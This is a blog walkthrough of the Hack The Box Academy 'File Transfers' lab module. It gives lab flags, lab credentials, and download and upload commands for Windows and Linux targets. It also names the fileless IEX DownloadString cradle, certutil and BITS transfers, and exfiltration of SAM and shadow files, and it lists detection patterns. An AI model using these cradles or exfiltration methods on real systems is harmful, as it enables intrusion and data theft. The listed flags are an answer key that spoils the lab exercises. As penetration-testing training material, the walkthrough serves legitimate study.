# HTB Labs: Part 2 - File Transfers - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-2-file-transfers/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 2 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into File Transfers (Tier 0 • Medium • Offensive). We break down the underlying mechanics of cross-platform file transfer tradecraft, living-off-the-land ingress/egress mechanisms, PowerShell download cradles, SMB/WebDAV shares, and payload staging across Linux and Windows environments, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | File Transfers |

| Official HTB Academy Track | https://academy.hackthebox.com/module/24 |

| Curriculum Tier & Difficulty | Tier 0 • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 2 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Windows Ingress Primitives: Employs PowerShell WebClient cradles (`DownloadFile`, `DownloadString`), `Invoke-WebRequest`, `certutil.exe -urlcache`, and BITSAdmin to stage payloads on hardened hosts.

- Linux Ingress Primitives: Utilizes native command-line tools including `curl`, `wget`, Python `urllib`, Netcat pipes, and Bash `/dev/tcp` file redirections.

- Encrypted & Obfuscated Egress: Exfiltrates sensitive host data (SAM hives, shadow hashes, SSH keys) using Base64 string encoding over DNS, HTTP POST requests, and WebDAV tunnels.

- Air-Gapped & Restricted Bypass: Implements multi-stage file transfers through intermediate jump hosts using Netcat relays, SSH tunnels, and Base64 clipboard pasting.

- Detection Evasion Considerations: Avoids writing binaries directly to disk by executing memory-resident scripts via `IEX (New-Object Net.WebClient).DownloadString()`.

## Executive Summary & Assessment Scope

File transfer tradecraft is an essential core capability in offensive operations, bridging the gap between initial code execution and full operational capability. In hardened enterprise environments, security controls such as AppLocker, restricted outbound firewall rules, and endpoint detection agents severely restrict arbitrary binary downloads.

This module deconstructs cross-platform file delivery techniques across Windows and Linux targets. We examine living-off-the-land (LOL) utilities native to the operating system, fileless memory execution cradles, non-interactive shell transfer strategies, and techniques for bypassing strict perimeter inspection. Every exercise is accompanied by verified command executions and flag validations.

## Hands-on Lab Walkthrough & Methodology

### File Transfers

#### Technical Methodology & Exploit Execution:

```
1
ssh <username>@<target-IP>
```

and then we will be requested to enter the password.
For windows – we will use xfreerdp with the command:

```
1
xfreerdp /v:<Target IP> /u:<username> /p:<password> /dynamic-resolution
```

Throughout the module, those steps will be referred as ‘login to the
Linux/Windows target machine’.

### Windows File Transfer Methods

Lab Question (Page 2): Download the file flag.txt from the web root using wget from the Pwnbox. Submit the contents of the file as your answer.

Flag / Answer: `b1a4ca918282fcd96004565521944a3b`

#### Technical Methodology & Exploit Execution:

running nmap, we can observe the target machine has http service
available, which may be enabling file download:

we will run the command:

```
1
wget http://<target-IP>/flag.txt
```

All we have to do is to cat the flag:

[img: Figure 2.1 — Lab execution and output verification (Page 2)]

[img: Figure 2.2 — Lab execution and output verification (Page 2)]
Figure 2.2 — Lab execution and output verification (Page 2)

[img: Figure 2.3 — Lab execution and output verification (Page 2)]
Figure 2.3 — Lab execution and output verification (Page 2)

Lab Question (Page 3): Upload the attached file named upload_win.zip to the target using the method of your choice. Once uploaded, unzip the archive, and run “hasher upload_win.txt” from the command line. Submit the generated hash as your answer .

Flag / Answer: `f458303ea783c224c6b4e7ef7f17eb9d`

#### Technical Methodology & Exploit Execution:

for this question we are provided with ‘upload_win.zip’ download
link.
Let’s download it to the pwnbox (by pasting the download link in the URL:

→

Now that the file is in the pwnbox, let’s upload it to the target machine for
analysis.
Now, Let’s RDP login to the target machine with the provided credentials from
the section: ‘htb-student:HTB_@cademy_stdnt!’

[img: Figure 3.1 — Lab execution and output verification (Page 3)]
Figure 3.1 — Lab execution and output verification (Page 3)

[img: Figure 3.2 — Lab execution and output verification (Page 3)]
Figure 3.2 — Lab execution and output verification (Page 3)

#### Technical Methodology & Exploit Execution:

```
1
python -m http.server 8080
```

to initiate http server in port 8080

While the server is listening, let’s download the file to the target machine.
Let’s open powershell on ‘htb-student\Documents’ , and download the file using
the command:

```
1
iwr -uri http://<attakcer-IP>:8080/upload_win.zip -outfile
```

upload_win.zip

Here is the file!

[img: Figure 4.1 — Lab execution and output verification (Page 4)]
Figure 4.1 — Lab execution and output verification (Page 4)

[img: Figure 4.2 — Lab execution and output verification (Page 4)]
Figure 4.2 — Lab execution and output verification (Page 4)

[img: Figure 4.3 — Lab execution and output verification (Page 4)]
Figure 4.3 — Lab execution and output verification (Page 4)

[img: Figure 4.4 — Lab execution and output verification (Page 4)]
Figure 4.4 — Lab execution and output verification (Page 4)

Lab Question (Page 5): Connect to the target machine via RDP and practice various file transfer operations (upload and download) with your attack host. Type “DONE” when finished.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

```
1
hasher upload_win.txt
```

We get the hash value.

Lab Question: Connect to the target machine via RDP and practice various file transfer operations (upload and download) with your attack host. Type “DONE” when finished.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

Let’s transfer the file to the target machine using ftp server we will set
on our pwnbox. First, let’s download the python module that allows us to do so:
‘pyftpdlib’ – we will install it with pip, using the command:

```
1
sudo pip3 install pyftpdlib
```

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

[img: Figure 5.3 — Lab execution and output verification (Page 5)]
Figure 5.3 — Lab execution and output verification (Page 5)

#### Technical Methodology & Exploit Execution:

```
1
sudo python3 -m pyftpdlib --port 21
```

On the target machine, we will download the file to C:\Users\Public, using the

```
1
2
3
powershell command:
(New-Object Net.WebClient).DownloadFile('ftp://10.10.14.116/upload_win.z
ip', 'C:\Users\Public\upload_win.zip')
```

And here is the downloaded file.

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

[img: Figure 6.2 — Lab execution and output verification (Page 6)]
Figure 6.2 — Lab execution and output verification (Page 6)

[img: Figure 6.3 — Lab execution and output verification (Page 6)]
Figure 6.3 — Lab execution and output verification (Page 6)

[img: Figure 6.4 — Lab execution and output verification (Page 6)]
Figure 6.4 — Lab execution and output verification (Page 6)

### Linux File Transfer Methods

Lab Question (Page 7): Download the file flag.txt from the web root using Python from the Pwnbox. Submit the contents of the file as your answer.

Flag / Answer: `5d21cf3da9c0ccb94f709e2559f3ea50`

#### Technical Methodology & Exploit Execution:

we will use the following python command:

```
1
2
python3 -c 'import
urllib.request;urllib.request.urlretrieve("http://`<target-IP>`/flag.txt", "flag.txt")'
```

when downloaded, we can cat the flag:

Lab Question: Upload the attached file named upload_nix.zip to the target using the method of your choice. Once uploaded, SSH to the box, extract the file, and `bash run "hasher <extracted file>" from the command line. Submit the generated` hash as your answer .

Flag / Answer: `159cfe5c65054bbadb2761cfa359c8b0`

#### Technical Methodology & Exploit Execution:

First, let’s download ‘upload_nix.zip’ to the pwnbox, just like we got
‘upload_win.zip’ in the windows equivalent question.

This time we will unzip the zip in the  pwnbox, and transfer the file in it to the
target machine.

Let’s unzip the ‘upload_nix.zip’ using the command:

```
1
unzip upload_nix.zip
```

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

[img: Figure 7.2 — Lab execution and output verification (Page 7)]
Figure 7.2 — Lab execution and output verification (Page 7)

We have the output file ‘upload_nix.txt’
Then, we will proceed with the same initialization of the python server (on the
pwnbox) in order to get ‘upload_nix.txt’ to the target machine
:

```
1
python -m http.server 8080
```

While the server is running, let’s ssh login to the target machine with the
provided credentials ‘htb-student:HTB_@cademy_stdnt!’.
When inside, we will download the the file with ‘wget’:

```
1
wget http://<attacker-IP>:8080/upload_nix.txt
```

Let’s run the hasher on the txt file:

```
1
hasher upload_nix.txt
```

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

[img: Figure 8.2 — Lab execution and output verification (Page 8)]
Figure 8.2 — Lab execution and output verification (Page 8)

[img: Figure 8.3 — Lab execution and output verification (Page 8)]
Figure 8.3 — Lab execution and output verification (Page 8)

Lab Question (Page 9): Connect to the target machine via SSH and practice various file transfer operations (upload and download) with your attack host (workstation). Type “DONE” when finished.

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

for download from the target machine – we can use curl (on the
pwnbox):

```
1
curl http://<target-IP>/flag.txt > flag.txt
```

For upload via ssh: we can use scp (on the pwnbox):

```
1
scp upload_nix.txt htb-student@<target-IP>:/home/htb-student
```

to upload ‘upload_nix’ to the target machine, to path ‘/home/htb-student’

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

[img: Figure 9.2 — Lab execution and output verification (Page 9)]
Figure 9.2 — Lab execution and output verification (Page 9)

### Transferring Files with Code

| Lab Question (Page 10) : Connect to the target machine via SSH (Username: htb- student | Password:HTB_@cademy_stdnt!) and practice various file transfer operations (upload and download) with your attack host. Type “DONE” when finished. |

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

let’s create on the pwnbox file called flag.txt, upload it to the target
machine and download it back.
Then let’s set on the pwnbox:

```
1
python -m http.server 8080
```

now we ssh login to the target machine, and download the flag using python:

```
1
2
python3 -c 'import
urllib.request;urllib.request.urlretrieve("http://`<attacker-IP>`:8080/flag.txt", "flag.txt")'
```

and confirm download on the target machine:

Now let’s set the server on the target machine, and download the file to the
pwnbox. And on the pwnbox – we will use ruby to download the file (not
before we remove the original flag on the pwnbox):

```
1
2
ruby -e 'require "net/http"; File.write("flag.txt",
Net::HTTP.get(URI.parse("http://`<target-IP>`:8080/flag.txt")))'
```

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

### Miscellaneous File Transfer Methods

| Lab Question (Page 11) : Use xfreerdp or rdesktop to connect to the target machine via RDP (Username: htb-student | Password:HTB_@cademy_stdnt!) and mount a Linux directory to practice file transfer operations (upload and download) with your attack host. Type “DONE” when finished. |

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

let’s RDP connect to the target machine using the provided credentials
‘htb-student:HTB_@cademy_stdnt!’.
Now, on the pwnbox let’s create a directory called ‘flag’ , and in it ‘flag.txt’ in it
we write ‘myflag’ .  Let’s get it on the target machine.

Let’s mount it on the windows machine using ‘xfreerdp’ using the command:

```
1
xfreerdp /v:<target-IP> /d:HTB /u:htb-student /p:HTB_@cademy_stdnt! /drive:linux,/home/htb-ac-1099135/flag
```

where ‘htb-ac-1099135’ is the pwnbox user.
when done, RDP window will be opened, let’s open ‘This PC’:

We have this linux drive – let’s enter it:

The flag is successfully mounted on the windows machine.

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

[img: Figure 11.2 — Lab execution and output verification (Page 11)]
Figure 11.2 — Lab execution and output verification (Page 11)

### Living off The Land

| Lab Question (Page 12) : Connect to the target machine via RDP ((Username: htb- student | Password:HTB_@cademy_stdnt!)) and use Living Off The Land techniques presented in this section or any other found on the LOLBAS and GTFOBins websites to transfer files between the Pwnbox and the Windows target. Type “DONE” when finished. |

Flag / Answer: `DONE`

#### Technical Methodology & Exploit Execution:

First, let’s RDP login to the target machine using the provided
credentials - ‘htb-student:HTB_@cademy_stdnt!’:
Now, let’s create on the pwnbox file ‘flag.txt’ – in it the content ‘myflag’.
Now, on the pwnbox – we will start the usual python server:

```
1
python -m http.server 8080
```

and on the windows target machine, we open powershell on ‘htb-
student\Documents’, and run the command:

```
1
2
Import-Module bitstransfer; Start-BitsTransfer -Source
"http://`<attacker-IP>`/flag.txt" -Destination ".\flag.txt"
```

And we have the flag transferred.

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

[img: Figure 12.2 — Lab execution and output verification (Page 12)]
Figure 12.2 — Lab execution and output verification (Page 12)

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

- Principle of Least Privilege (PoLP): Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).

- Input Validation & Parameterization: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.

- Network Boundary Segmentation: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.

- Telemetry & Threat Detection: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |

| Primary Tactic | Enterprise Penetration Testing & Adversary Simulation |

| Mitre Techniques | T1105, T1041, T1048.003, T1071.001 |

| Common Weakness Enumerations | CWE-200, CWE-319 |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |

| T1105 | Ingress Tool Transfer | Command and Control | Downloading exploitation binaries, LinPEAS/WinPEAS, and scripts |

| T1041 | Exfiltration Over C2 Channel | Exfiltration | Exfiltrating SAM, SYSTEM, shadow files over HTTP/SMB/FTP |

| T1048.003 | Exfiltration Over Alternative Protocol: Symmetric Protocol | Exfiltration | Base64 string exfiltration through DNS or ICMP |

| T1071.001 | Application Layer Protocol: Web Protocols | Command and Control | Python SimpleHTTPServer, Certutil, Bitsadmin transfers |

### Identified Common Weakness Enumerations (CWE)

- [CWE-200 : Exposure of Sensitive Information to an Unauthorized Actor](https://cwe.mitre.org/data/definitions/200.html)

- [CWE-319 : Cleartext Transmission of Sensitive Information](https://cwe.mitre.org/data/definitions/319.html)

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Sysmon Event ID 1: Monitor execution of `certutil.exe -urlcache -split -f`, `bitsadmin.exe /transfer`, or `curl.exe` with external IP destinations.

- Sysmon Event ID 3: High-volume outbound network connections from non-browser administrative binaries (`powershell.exe`, `cmd.exe`).

- Linux Auditd: Alert on curl/wget child processes spawned from web service daemon users (`www-data`, `apache`, `nginx`).

## Authoritative References & Recommended Reading

- [HTB Academy: File Transfers Module](https://academy.hackthebox.com/module/24) — Official Hack The Box curriculum track

- [LOLBAS Project: Windows Living Off The Land Binaries](https://lolbas-project.github.io/) — Complete reference of built-in Windows binaries usable for file ingress/egress

- [GTFOBins: File Transfer Binaries](https://gtfobins.github.io/) — Unix binaries capable of remote file upload and download

- [PayloadsAllTheThings: File Transfer Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings) — Comprehensive operational transfer commands across OS platforms

 Fast Lab Solutions & Flags Summary Cheatsheet Component 

Exercise Summary

### Questions & Targets Summary

        Quick reference table of questions, target commands, and checkpoints covered in this module.
      

0 Questions

| Page / # | Lab Question | Flag / Answer | Walkthrough |

 Bottom Series Next/Previous Controls 

← Previous in series HTB Labs: Part 1 - Getting Started - Full Solutions
Next in series → HTB Labs: Part 3 - Information Gathering (Web Edition) - Full Solutions
